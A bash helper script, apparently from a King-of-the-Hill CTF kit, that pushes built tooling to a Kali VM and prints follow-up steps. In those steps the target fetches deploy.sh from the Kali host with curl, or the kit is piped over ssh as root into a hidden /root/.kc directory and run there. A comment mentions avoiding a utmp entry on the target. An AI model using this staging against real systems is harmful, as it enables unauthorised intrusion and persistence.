#!/bin/bash
# push.sh — copy the built kit to the Kali VM, ready to serve to the target.
#
#   ./scripts/push.sh --dest kali@192.168.157.133 -i ~/.ssh/kali_ctf
#   ./scripts/push.sh                       # uses $KHOST (default `kali`)
#
# Runs on Windows (git-bash or WSL). Nothing here touches the target box.
#
# Two ssh builds can be on PATH and they disagree about paths:
#   * Windows OpenSSH — needs C:/Users/... for -i and reads %USERPROFILE%/.ssh
#   * Linux/MSYS ssh  — needs /mnt/c/... or /c/..., and refuses keys with
#                       mode > 600 (the Windows mount is 0777, so the key is
#                       copied to a private temp file first)
# This script detects which one it has and prepares paths for it.
usage() {
  cat <<'USAGE'
push.sh — доставити dist/ на Kali
  --dest user@host   адреса (типово kali)
  -i, --key FILE     ssh-ключ
  -o, --opt "..."    додаткові опції ssh
USAGE
}

set -eu

HOST=${KHOST:-kali}
KEY=${KKEY:-}
DEST=ctf/kothkit
SSH_OPTS=""

while [ $# -gt 0 ]; do
  case $1 in
    --dest) HOST=$2; shift 2 ;;
    -i|--key) KEY=$2; shift 2 ;;
    -o|--opt) SSH_OPTS="$SSH_OPTS $2"; shift 2 ;;
    -h|--help) usage; exit 0 ;;
    *) echo "push: unknown arg $1" >&2; exit 2 ;;
  esac
done

HERE=$(cd -- "$(dirname -- "$0")/.." && pwd)
[ -d "$HERE/dist" ] || { echo "push: no dist/ — run build.sh first" >&2; exit 1; }

# ---- which ssh is this? -----------------------------------------------------
SSH_VERSION=$(ssh -V 2>&1 || true)
case $SSH_VERSION in
  *OpenSSH_for_Windows*) SSH_KIND=win ;;
  *) SSH_KIND=posix ;;
esac
echo "push: ssh=$SSH_KIND ($SSH_VERSION)"

# POSIX form -> drive form (C:/Users/...), needed by Windows ssh
winkey() {
  case $1 in
    /mnt/[a-z]/*) printf '%s:/%s' "$(printf '%s' "${1:5:1}" | tr a-z A-Z)" "${1:7}" ;;
    /[a-z]/*)     printf '%s:/%s' "$(printf '%s' "${1:1:1}" | tr a-z A-Z)" "${1:3}" ;;
    *)            printf '%s' "$1" ;;
  esac
}
# whatever the shell gave us -> a POSIX path this shell can read
posixpath() {
  case $1 in
    [A-Za-z]:/*) printf '/mnt/%s/%s' "$(printf '%s' "${1:0:1}" | tr A-Z a-z)" "${1:3}" ;;
    *)           printf '%s' "$1" ;;
  esac
}

CLEANUP=""
trap '[ -n "$CLEANUP" ] && rm -f "$CLEANUP"' EXIT

if [ -n "$KEY" ]; then
  KP=$(posixpath "$KEY")
  # expand a leading ~ that the shell did not (quoted argument)
  case $KP in "~/"*) KP="$HOME/${KP#\~/}" ;; esac
  [ -f "$KP" ] || { echo "push: key not found: $KP" >&2; exit 1; }
  if [ "$SSH_KIND" = win ]; then
    KEY=$(winkey "$KP")
  else
    # Windows-mounted keys are 0777 and ssh refuses them; make a private copy
    mode=$(stat -c %a "$KP" 2>/dev/null || echo 777)
    case $mode in 600|400) KEY=$KP ;; *)
      tmp=$(mktemp "${TMPDIR:-/tmp}/kothkey.XXXXXX")
      cat -- "$KP" >"$tmp"
      chmod 600 "$tmp"
      KEY=$tmp; CLEANUP=$tmp
      echo "push: key copy -> $tmp (0600)"
      ;;
    esac
  fi
fi

# -T everywhere: push runs non-interactive commands on the VM, and a tty would
# put a utmp entry on the target for no reason.
SSH() { # shellcheck disable=SC2086
  ssh -T -o ConnectTimeout=10 -o StrictHostKeyChecking=accept-new \
      ${KEY:+-i "$KEY"} $SSH_OPTS "$@"; }

echo "== reachability: $HOST"
SSH "$HOST" 'uname -sr; id -un' || {
  echo "push: cannot ssh to $HOST." >&2
  echo "      be explicit: scripts/push.sh --dest kali@192.168.157.133 -i ~/.ssh/kali_ctf" >&2
  exit 1; }

echo "== staging ~/$DEST"
SSH "$HOST" "mkdir -p ~/$DEST"
tar -C "$HERE/dist" -czf - . | SSH "$HOST" "tar -C ~/$DEST -xzf -"
SSH "$HOST" "cd ~/$DEST && chmod 755 *.sh 2>/dev/null; ls -l; file kingd kgremove procscan | cut -c1-70"

cat <<EOF

staged on $HOST:~/$DEST

next:
  [Kali]   cd ~/$DEST && python3 -m http.server 8080
  [Target] curl -s http://10.8.N.x:8080/deploy.sh -o /tmp/d.sh

  one-shot push over an existing ssh session (no http server):
  [Kali]   tar -C ~/$DEST -czf - . | ssh root@10.0.N0.10 'mkdir -p /root/.kc && tar -C /root/.kc -xzf -'
  [Target] cd /root/.kc && bash deploy.sh -t 'TEAM-NAME'
EOF
